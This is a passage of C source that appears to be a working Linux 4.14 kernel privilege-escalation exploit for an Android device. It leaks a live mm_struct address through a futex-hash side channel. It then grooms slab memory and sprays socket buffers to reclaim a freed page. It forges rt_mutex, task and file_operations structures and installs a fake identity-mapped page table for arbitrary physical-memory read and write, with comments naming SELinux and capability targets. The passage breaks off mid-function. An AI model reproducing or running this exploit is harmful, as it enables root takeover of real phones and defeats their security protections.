/* SPDX-License-Identifier: AGPL-3.0-only
 * Portions derived from GhostLock-OPPO-PCKM00 (Apache-2.0); see NOTICE. */
#include "common.h"
#include <poll.h>
#include "kernelsnitch/kernelsnitch.h"

static unsigned char *skb_buf;
static int reclaim_sv[2] = {-1, -1};

uintptr_t page_base;
uintptr_t last_leaked_mm;

ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms) {
  struct pollfd pfd = { fd, POLLIN, 0 };
  int r = poll(&pfd, 1, ms);
  if (r <= 0) return -1;
  return read(fd, buf, n);
}

void log_meminfo(const char *tag) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) { pr_warning("meminfo %s open failed\n", tag); return; }
  long slab = -1, freek = -1, avail = -1, shmem = -1, anon = -1, pgtbl = -1;
  char line[256];
  while (fgets(line, sizeof(line), f)) {
    long v;
    if (sscanf(line, "Slab: %ld kB", &v) == 1) slab = v;
    else if (sscanf(line, "MemFree: %ld kB", &v) == 1) freek = v;
    else if (sscanf(line, "MemAvailable: %ld kB", &v) == 1) avail = v;
    else if (sscanf(line, "Shmem: %ld kB", &v) == 1) shmem = v;
    else if (sscanf(line, "AnonPages: %ld kB", &v) == 1) anon = v;
    else if (sscanf(line, "PageTables: %ld kB", &v) == 1) pgtbl = v;
  }
  fclose(f);
  pr_info("meminfo %s Slab=%ldkB MemFree=%ldkB MemAvail=%ldkB Shmem=%ld Anon=%ld PgTbl=%ld\n",
          tag, slab, freek, avail, shmem, anon, pgtbl);
}
int g_probe_skip_lock_self;
int ctrl_no_send;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
char ashmem_path[256] = "/dev/ashmem";

size_t ks_override_threshold_mult = 0;
size_t ks_override_missing = 0;
size_t ks_override_slab_order = 0;
size_t ks_override_hashsize = 0;
size_t ks_override_stride_a = 0;
size_t ks_override_stride_b = 0;

















__attribute__((weak))


__attribute__((weak))


void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)P0_KERNEL_PHYS_LOAD,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}



void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_BATCH;
  attr.sched_nice = nice_value;
  return syscall(SYS_sched_setattr, tid, &attr, 0);
}











uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = P0_KERNEL_PHYS_LOAD + off;
  return ((phys - P0_PHYS_OFFSET) | P0_PAGE_OFFSET);
}



uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr);
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}





void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

uintptr_t fops_table_slide = 0;

static uintptr_t fops_addr(uintptr_t image_addr) {
  return image_addr + fops_table_slide;
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF,
        fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  /* 4.14: configfs has NO read_iter/write_iter; VFS falls back to
   * f_op->read / f_op->write. Point those at the bin_file handlers and
   * keep the iter slots NULL so pwrite()/pread() hit configfs. */
  put64(p, off + FOPS_READ_ITER_OFF, 0);
  put64(p, off + FOPS_WRITE_ITER_OFF, 0);
  put64(p, off + FOPS_READ_OFF, fops_addr(CONFIGFS_READ_BIN_FILE));
  put64(p, off + FOPS_WRITE_OFF, fops_addr(CONFIGFS_WRITE_BIN_FILE));
  put64(p, off + FOPS_IOCTL_OFF, fops_addr(ASHMEM_IOCTL));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, fops_addr(ASHMEM_COMPAT_IOCTL));
  put64(p, off + FOPS_MMAP_OFF, fops_addr(ASHMEM_MMAP));
  put64(p, off + FOPS_OPEN_OFF, fops_addr(ASHMEM_OPEN));
  put64(p, off + FOPS_RELEASE_OFF, fops_addr(ASHMEM_RELEASE));
  put64(p, off + FOPS_SPLICE_READ_OFF, fops_addr(GENERIC_FILE_SPLICE_READ));
  put64(p, off + FOPS_SHOW_FDINFO_OFF, 0);
}







pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}



int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

















int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    fake_parent = fake_fops;
    fake_right = data_addr(ASHMEM_MISC_FOPS);
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    fake_parent = data_addr(ASHMEM_MISC_FOPS) - 8;
    fake_right = fake_fops;
    fake_left = payload_base + LEFT_OFF;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

  uintptr_t write_pc = fake_fops;
  uintptr_t write_right = data_addr(ASHMEM_MISC_FOPS);
  uintptr_t write_left = 0;
  uint64_t waiter_task = text_addr(INIT_TASK);
  uint64_t task_group = text_addr(ROOT_TASK_GROUP);
  uint64_t pi_top_task = text_addr(INIT_TASK);
  if (payload_mode == PAGE_PAYLOAD_SLIDE || payload_mode == PAGE_PAYLOAD_SLIDE_FOPS) {
    write_pc = 0;
    write_right = 0;
    write_left = 0;
    waiter_task = SLIDE_INIT_TASK;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = SLIDE_INIT_TASK;
  }

  /* PD2156：reclaim 页可能是 skb1 的 frag（payload↔页偏移差 0xEC0）或 skb2 的
   * frag（差 0x9000）。两种映射下，同一绝对地址对应的 payload 偏移相差
   * 0x9000-0xEC0 = 0x8140。因此把布局复制到 +0x8140，双映射兼容。 */
  static const size_t payload_bases[] = { 0, ORDER3_SIZE, 0x8140 };
  for (size_t bi = 0; bi < sizeof(payload_bases)/sizeof(payload_bases[0]); ++bi) {
    unsigned char *p = skb_buf + payload_bases[bi] + SKB_FRAG_BIAS;

    /* PD2156: 4.14 结构体区域先清零（页填充为 0x41，未初始化字段会被误读） */
    memset(p + LOCK_OFF, 0, 0x20);
    memset(p + W0_OFF, 0, 0x60);
    memset(p + FAKE_TASK_OFF, 0, 0xba8);
    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE || payload_mode == PAGE_PAYLOAD_SLIDE_FOPS) {
      /* 让 rt_mutex_top_waiter() 返回 fake_lock 自身：leftmost=fake_lock，
       * 并把 fake_lock+0x38（rt_mutex_waiter.lock 字段）回指 fake_lock，
       * 以满足 BUG_ON(w->lock != lock)。owner=0 使链条在 dequeue/enqueue
       * 写完成后立即结束。 */
      put64(p, LOCK_OFF + 0x08, 0);
      if (!g_probe_skip_lock_self) {
        put64(p, LOCK_OFF + 0x10, fake_lock);
        put64(p, LOCK_OFF + 0x38, fake_lock);
      }
      put64(p, LOCK_OFF + 0x18, 0);
    } else {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    }

    put64(p, W0_OFF + 0x00, 1);
    put64(p, W0_OFF + 0x08, 0);
    put64(p, W0_OFF + 0x10, 0);
    put32(p, W0_OFF + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
    put32(p, W0_OFF + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_TASK_OFF, waiter_task);
    put64(p, W0_OFF + FAKE_WAITER_LOCK_OFF, fake_lock);
    put32(p, W0_OFF + FAKE_WAITER_WAKE_STATE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_WW_CTX_OFF, 0);

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 0);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
    } else {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_STATE_OFF, FAKE_TASK_STATE);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_ON_RQ_OFF, 0);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_SCHED_CLASS_OFF,
          text_addr(FAIR_SCHED_CLASS));

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    } else {
      /* MAPTEST：若该页确实载有 payload，则在若干可能映射 S 下，
       * page+0 处都可读出可用的 fake rt_mutex（leftmost=self=base，
       * (base+0x38)=base 通过 rt_mutex_top_waiter 的 BUG_ON）。
       * 用于 mapwrite 探针：链写 page+0x800 后从 skb recv 里搜索标记。 */
      static const size_t maptest_off[] = { 0x0, 0x1000, 0x2000, 0x3000,
                                            0x4000, 0x5000, 0x6000, 0x7000,
                                            0xEC0, 0x9000 };
      for (size_t mi = 0; mi < sizeof(maptest_off)/sizeof(maptest_off[0]); mi++) {
        size_t P = maptest_off[mi];
        /* 防止越界写（skb_buf 大小为 SKB_SEND_SIZE）：副本可能超出缓冲。 */
        size_t abs_off = (size_t)((p - skb_buf) + P);
        if (abs_off + 0x40 > SKB_SEND_SIZE) continue;
        put32(p, P + 0x00, 0);
        put64(p, P + 0x08, 0);
        put64(p, P + 0x10, base);
        put64(p, P + 0x18, 0);
        put64(p, P + 0x38, base);
      }
    }
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    } else {
      /* fake PGD：512 条 1GB block 描述符，恒等映射 VA == phys
       * （VA pi*1GB -> phys pi*1GB），内核态 copy_{to,from}_user 即可直接
       * 读写任意物理内存（agent 的 buffer VA 就取物理地址）。 */
      /* fake PGD：512 条 1GB block 恒等映射（VA phys -> phys）。 */
      /* 只映射 block 1（VA/phys 1GB..2GB 恒等）：本机所有写目标
       * （capable 头 0x41d01f90、selinux 0x41d02af8、ashmem fops 0x42691710）
       * 都在 phys 1-2GB。其余 511 项保持 0 后，后台 rmap 遍历 agent 的真实用户
       * 映射（高 VA）会看到 pgd 项为 0 并安全返回，不再因 fake 页表崩溃。 */
      for (size_t pi = 0; pi < 512; pi++) {
        if (pi != 1) continue;
        size_t off = PGD_PAYLOAD_OFF + pi * 8;
        if ((size_t)((p - skb_buf) + off) + 8 <= SKB_SEND_SIZE)
          put64(p, off, ((uint64_t)pi << 30) | PGD_BLOCK_FLAGS);
      }
    }
    /* SLIDE_FOPS：额外嵌入 fake fops 表（偏移 0x140 起，与 maptest/PGD 不重叠） */
    if (payload_mode == PAGE_PAYLOAD_SLIDE_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    }
  }
  return 1;
}

/* PD2156/4.14.186：mm cache SLUB order=3、对象步长 0x380、futex hashsize=2048。
 * 这些必须作为 KernelSnitch 默认参数，否则扫描几何错误会漏掉真实 mm。 */
static void ks_set_pd2156_defaults(void) {
  ks_override_hashsize = 2048;
  ks_override_stride_a = 0x380;
  ks_override_stride_b = 0x380;
  ks_override_slab_order = 3;
  ks_override_missing = 0;
  ks_override_threshold_mult = 0;
}



/* ===== 物理读 agent =====
 * 子进程先跑 KernelSnitch 碰撞测量（父进程 bruteforce 得到其存活 mm），
 * 随后阻塞在 pipe_write 内核路径上（pipe 已满，尚未拷贝任何数据）。
 * 父进程用 UAF 写原语把 agent->mm->pgd 改成 fake PGD（恒等物理映射）。
 * 父进程再 drain pipe 唤醒 agent：agent 在内核态经 fake 页表从物理地址
 * （buffer VA == phys）拷贝数据进 pipe，然后再次阻塞（永不返回用户态）。 */
uintptr_t agent_phys_target = 0x40080000;



/* 写 agent：子进程负责把父进程送来的数据写入物理地址 agent_phys_target。
 * 用 socketpair + recv(MSG_WAITALL, count=巨大)：拷贝收到的数据后仍在内核中
 * 等待剩余字节（永不返回用户态，避免 mm 销毁触发 pgd_free 释放 fake 页）。
 * 父进程保存 sock_out（发送端），数据会按顺序写到 phys target 起。 */
static int wsock_pair[2] = { -1, -1 };
static int wsock_pair2[2] = { -1, -1 };





/* 受控跨缓存页回收：
 * 依次创建 N=72 个 pause 子进程（索引 35 的进程负责 KernelSnitch 碰撞测量，
 * 其 mm 一定位于“整页都是我们对象”的 SLUB slab 页——无论当前 partial slab
 * 还剩 r(0..36) 个空位，第 36 个分配对象都落在新开的空 slab 里）。
 * 用 /proc/<pid>/mem 打开 pin 住各 mm；泄漏目标进程 mm 地址后全部 kill，
 * 最后关闭目标 mm 的 memfd，使其所在页最后退回 buddy，然后立即 sendmsg 回收。 */
#define CTRL_CHILDREN 432
#define CTRL_VICTIM_IDX 216

static struct kernelsnitch_shared_state *ctrl_ks;
static int ctrl_sync[2];

static pid_t clone_ctrl_ks_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) _exit(0);
    pin_to_core(CORE);
    close(ctrl_sync[0]);
    kernelsnitch_find_collisions(ctrl_ks);
    char c = 1;
    ssize_t w = write(ctrl_sync[1], &c, 1);
    (void)w;
    close(ctrl_sync[1]);
    for (;;) pause();
  }
  return child;
}



/* v5 受控回收（散射 partial 法）
 * 4.14 SLUB：空 slab 先冻结进 per-CPU partial，drain 时仅当
 * node nr_partial >= min_partial(5) 才 discard 回 buddy。
 * 因此：先在大部分 slab 里零散释放少量对象，制造大量 partial slab；
 * 再释放目标 chunk 其余对象，最后释放 victim —— 目标空页在 drain 时
 * 必被 discard。邻居 slab 仍近满，避免 buddy 合并，目标页处于 order3
 * 空闲链表前端，随后 skb frag 分配即可拿到。 */
#define CTRL_CHUNKS 64
#define CTRL_OBJ_PER_SLAB 36
#define CTRL_N (CTRL_CHUNKS * CTRL_OBJ_PER_SLAB)
#define CTRL_VCHUNK 20
#define CTRL_VIDX (CTRL_VCHUNK * CTRL_OBJ_PER_SLAB)

/* 运行期随机 victim chunk：同一 boot 内每次 prepare 选择不同 slab，
 * 避免固定 chunk 连续落在“含外来对象/位置不利”的 slab 上。 */
static int ctrl_vchunk = CTRL_VCHUNK;
static int ctrl_vidx = CTRL_VIDX;
static unsigned ctrl_rng = 0x9e3779b9u;

/* victim（KernelSnitch 进程）内有 4096 个 futex waiter 线程，SIGKILL 后
 * 这些线程异步退出，mm_users 可能尚未归零。关闭 memfd 前先等待，确保
 * mm 对象真正被释放（目标页此时还未释放，延迟不会丢失回收窗口）。 */


static void ctrl_kill_wait_close(pid_t *children, int *memfds, int i) {
  if (children[i] > 0) { kill(children[i], SIGKILL); waitpid(children[i], NULL, 0); children[i] = -1; }
  if (memfds[i] >= 0) { close(memfds[i]); memfds[i] = -1; }
}

/* v27: 一次性预喷 order3 页，占用空闲 order3 块以抑制 victim 页 discard 时
 * 与其物理 buddy 合并成高阶块（合并后 order3 发送永远拿不到目标页）。 */
static int spray_fds[512];
static int spray_nfd = 0;
static int spray_done = 0;
static int spray_disabled = 0;


static void spray_prewarm_once(unsigned char *payload) {
  static int done = 0;
  static int *fds = spray_fds;
  int *nfd_p = &spray_nfd;
  if (done || spray_disabled) return;
  done = 1;
  spray_done = 1;
  const int NPAIR = 64, PER = 32;
  struct iovec iov = { payload, SKB_SEND_SIZE };
  struct msghdr msg; memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov; msg.msg_iovlen = 1;
  int sent = 0;
  for (int i = 0; i < NPAIR; i++) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) break;
    int sb = 1 << 23;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
    int fl = fcntl(sv[0], F_GETFL, 0);
    if (fl >= 0) fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
    fds[(*nfd_p)++] = sv[0]; fds[(*nfd_p)++] = sv[1];
    for (int k = 0; k < PER; k++) { if (sendmsg(sv[0], &msg, MSG_DONTWAIT) <= 0) break; sent++; }
  }
  pr_info("ctrl: v27 pre-spray messages=%d order3_pages~%d\n", sent, sent * 2);
}

uintptr_t prepare_controlled_page(int payload_mode) {
  ks_set_pd2156_defaults();
  pin_to_core(CORE);
  ctrl_rng = ctrl_rng * 1103515245u + 12345u;
  ctrl_vidx = CTRL_N / 2 + (int)((ctrl_rng >> 8) % 200u) - 100;
  if (ctrl_vidx < 80) ctrl_vidx = 80;
  if (ctrl_vidx > CTRL_N - 80) ctrl_vidx = CTRL_N - 80;
  ctrl_vchunk = ctrl_vidx / CTRL_OBJ_PER_SLAB;
  const int vidx = ctrl_vidx;
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ctrl_ks = kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
  log_meminfo("ctrl-ks-setup-done");
  SYSCHK(pipe(ctrl_sync));
  pid_t *children = calloc(CTRL_N, sizeof(pid_t));
  int *memfds = calloc(CTRL_N, sizeof(int));
  for (int i = 0; i < CTRL_N; i++) { memfds[i] = -1; children[i] = -1; }
  for (int i = 0; i < CTRL_N; i++)
    children[i] = (i == vidx) ? clone_ctrl_ks_child() : clone_child();
  log_meminfo("ctrl-children-cloned");
  for (int i = 0; i < CTRL_N; i++) memfds[i] = open_memfd(children[i]);
  close(ctrl_sync[1]);
  char c = 0;
  ssize_t rd = read_timeout_ms(ctrl_sync[0], &c, 1, 180000);
  close(ctrl_sync[0]);
  uintptr_t leaked = (uintptr_t)-1;
  if (rd == 1 && kernelsnitch_found_collisions(ctrl_ks)) {
    kernelsnitch_bruteforce(ctrl_ks);
    leaked = ctrl_ks->mm_struct;
  }
  if (ctrl_ks) { kernelsnitch_cleanup(ctrl_ks); ctrl_ks = NULL; }
  if (leaked == (uintptr_t)-1) {
    pr_warning("ctrl: leak failed\n");
    for (int i = 0; i < CTRL_N; i++) ctrl_kill_wait_close(children, memfds, i);
    free(children); free(memfds);
    return 0;
  }
  ks_scan_set_hint(leaked);
  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);
  pr_success("ctrl: leaked live child mm=%016zx base=%016zx (vidx=%d)\n", leaked, base, vidx);
  if (!skb_buf) skb_buf = malloc(SKB_SEND_SIZE);
  if (!prepare_skb_payload(base, payload_mode)) { free(children); free(memfds); return 0; }
  pin_to_core(CORE);
  spray_prewarm_once(skb_buf);   /* v27: 预喷 order3 页抑制 buddy 合并（64 socket） */
  /* 头对象预热（小消息，无 frag） */
  {
    int pws[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, pws) == 0) {
      static char small[0x800];
      memset(small, 0x5A, sizeof(small));
      int psb = 1 << 22;
      setsockopt(pws[0], SOL_SOCKET, SO_SNDBUF, &psb, sizeof(psb));
      struct iovec siov = { small, sizeof(small) };
      struct msghdr smsg; memset(&smsg, 0, sizeof(smsg));
      smsg.msg_iov = &siov; smsg.msg_iovlen = 1;
      for (int i = 0; i < 512; i++) { if (sendmsg(pws[0], &smsg, MSG_DONTWAIT) <= 0) break; }
      size_t target = 480 * sizeof(small), dr = 0;
      unsigned char *buf = malloc(0x1000);
      while (buf && dr < target) { ssize_t n = recv(pws[1], buf, 0x1000, 0); if (n <= 0) break; dr += (size_t)n; }
      free(buf);
    }
  }
  /* reclaim sockets */
  int sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, sv));
  int sndbuf = 1 << 23;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int fl = fcntl(sv[0], F_GETFL, 0);
  if (fl >= 0) fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
  /* 关键：不关闭旧的 reclaim socket！其 skb 页可能正是之前某个 agent 的
   * fake PGD 页；若释放后该页被复用为其他进程的页表，而 agent 的 mm->pgd
   * 仍指向它，会破坏页表（实测导致 pem/binder 进程 GUP 崩溃）。泄漏这些
   * fds/页（每 prepare ~4MB）以保证 fake PGD 页始终有效。 */
  reclaim_sv[0] = sv[0]; reclaim_sv[1] = sv[1];
  /* v28：先释放 victim（其 slab 首次 free 即冻结），再释放窗口兄弟。
   * 这样 victim slab 一定以"空+冻结"状态进入后续 drain，避免以非空状态
   * 被 deactivate 到 node partial 后无法 discard（此前 miss 的主要来源之一）。 */
  const int wlo = vidx - 35, whi = vidx + 35;
  if (children[vidx] > 0) {
    kill(children[vidx], SIGKILL);
    waitpid(children[vidx], NULL, 0);
    children[vidx] = -1;
  }
  usleep(120000);
  if (memfds[vidx] >= 0) { close(memfds[vidx]); memfds[vidx] = -1; }
  for (int i = wlo; i <= whi; i++) {
    if (i == vidx) continue;
    ctrl_kill_wait_close(children, memfds, i);
  }
  /* seeds: 窗口外 24 个 chunk 各释放首个对象 -> put 事件触发 drain */
  int seeds = 0;
  for (int ch = 0; ch < CTRL_CHUNKS && seeds < 24; ch++) {
    int idx0 = ch * CTRL_OBJ_PER_SLAB;
    if (idx0 >= wlo - CTRL_OBJ_PER_SLAB && idx0 <= whi + CTRL_OBJ_PER_SLAB) continue;
    ctrl_kill_wait_close(children, memfds, idx0);
    seeds++;
  }
  /* 立即 64 条 64K（两个 socket） */
  struct iovec iov = { skb_buf, SKB_SEND_SIZE };
  struct msghdr msg; memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov; msg.msg_iovlen = 1;
  int sent_cnt = 0;
  for (int i = 0; i < 32; i++) { if (sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  {
    static int rs2[2] = { -1, -1 };
    if (rs2[0] < 0) {
      int s2[2];
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s2) == 0) {
        int sb2 = 1 << 23;
        setsockopt(s2[0], SOL_SOCKET, SO_SNDBUF, &sb2, sizeof(sb2));
        int f2 = fcntl(s2[0], F_GETFL, 0);
        if (f2 >= 0) fcntl(s2[0], F_SETFL, f2 | O_NONBLOCK);
        rs2[0] = s2[0]; rs2[1] = s2[1];
      }
    }
    if (rs2[0] >= 0) for (int i = 0; i < 32; i++) { if (sendmsg(rs2[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  }
  {
    static int rs3[2] = { -1, -1 }, rs4[2] = { -1, -1 };
    if (rs3[0] < 0) {
      int s3[2], s4[2];
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s3) == 0) {
        int sb = 1 << 23; setsockopt(s3[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
        int f3 = fcntl(s3[0], F_GETFL, 0); if (f3 >= 0) fcntl(s3[0], F_SETFL, f3 | O_NONBLOCK);
        rs3[0] = s3[0]; rs3[1] = s3[1];
      }
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s4) == 0) {
        int sb = 1 << 23; setsockopt(s4[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
        int f4 = fcntl(s4[0], F_GETFL, 0); if (f4 >= 0) fcntl(s4[0], F_SETFL, f4 | O_NONBLOCK);
        rs4[0] = s4[0]; rs4[1] = s4[1];
      }
    }
    if (rs3[0] >= 0) for (int i = 0; i < 32; i++) { if (sendmsg(rs3[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
    if (rs4[0] >= 0) for (int i = 0; i < 32; i++) { if (sendmsg(rs4[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  }
  {
    static int ex[8][2];
    static int ex_init = 0;
    if (!ex_init) {
      ex_init = 1;
      for (int k = 0; k < 4; k++) {
        int s5[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, s5) == 0) {
          int sbx = 1 << 23; setsockopt(s5[0], SOL_SOCKET, SO_SNDBUF, &sbx, sizeof(sbx));
          int f5 = fcntl(s5[0], F_GETFL, 0); if (f5 >= 0) fcntl(s5[0], F_SETFL, f5 | O_NONBLOCK);
          ex[k][0] = s5[0]; ex[k][1] = s5[1];
        } else { ex[k][0] = -1; }
      }
    }
    for (int k = 0; k < 4; k++) {
      if (ex[k][0] < 0) continue;
      for (int i = 0; i < 32; i++) { if (sendmsg(ex[k][0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
